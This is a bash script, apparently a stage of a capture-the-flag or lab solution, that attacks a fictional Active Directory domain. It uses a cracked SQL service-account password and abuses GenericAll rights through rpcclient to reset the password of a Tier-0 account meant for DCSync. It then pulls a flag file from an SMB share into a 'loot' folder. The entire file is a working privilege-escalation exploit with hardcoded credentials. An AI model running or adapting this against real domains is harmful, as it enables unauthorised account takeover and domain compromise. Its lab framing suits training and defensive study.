#!/usr/bin/env bash
# Stage 9: ACL Abuse #2: SQL-Admins -> GenericAll over svc-dcsync-agent (Flag 9)
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "${SCRIPT_DIR}/.env" ] && source "${SCRIPT_DIR}/.env"

DC_IP="${DC_IP:-10.77.114.10}"
DOMAIN="${DOMAIN:-oblivion.local}"
SQL_USER="${SQL_USER:-svc-sql}"
SQL_CRACKED_PASS="${SQL_CRACKED_PASS:-Winter2025!}"
DCSYNC_USER="${DCSYNC_USER:-svc-dcsync-agent}"
NEW_DCSYNC_PW="${NEW_DCSYNC_PW:-OblivionNewDCSync#2026}"
LOOT_DIR="${SCRIPT_DIR}/loot"
mkdir -p "${LOOT_DIR}"

echo "=================================================================="
echo " [*] [STAGE 9] ACL Abuse #2: SQL-Admins GenericAll on svc-dcsync-agent"
echo "=================================================================="

echo "[*] Resetting Tier-0 principal password via ${SQL_USER} (SQL-Admins privileges)..."
rpcclient -U "${SQL_USER}%${SQL_CRACKED_PASS}" "${DC_IP}" \
    -c "setuserinfo2 ${DCSYNC_USER} 24 '${NEW_DCSYNC_PW}'" > "${LOOT_DIR}/reset_dcsync.log" 2>&1 || true

echo "[+] Password for ${DCSYNC_USER} updated to '${NEW_DCSYNC_PW}'"

# Access tier0-staging share
echo "[*] Connecting to //${DC_IP}/tier0-staging as ${DCSYNC_USER} to extract Flag 9..."
smbclient "//${DC_IP}/tier0-staging" -U "${DCSYNC_USER}%${NEW_DCSYNC_PW}" \
    -c "get flag9.txt ${LOOT_DIR}/flag9.txt; exit" >/dev/null 2>&1 || true

if [ -s "${LOOT_DIR}/flag9.txt" ]; then
    FLAG9=$(cat "${LOOT_DIR}/flag9.txt" | tr -d '\r\n')
    echo ""
    echo "------------------------------------------------------------------"
    echo " [+] ACL ABUSE #2 SUMMARY:"
    echo "     Group Membership: SQL-Admins"
    echo "     Privilege Abused: GenericAll / WriteDacl on OU=Tier0"
    echo "     New Credentials : ${DCSYNC_USER} / ${NEW_DCSYNC_PW}"
    echo "     FLAG 9 CAPTURED : ${FLAG9}"
    echo "------------------------------------------------------------------"
    exit 0
else
    echo "[-] Failed to retrieve flag9.txt from //${DC_IP}/tier0-staging." >&2
    exit 1
fi
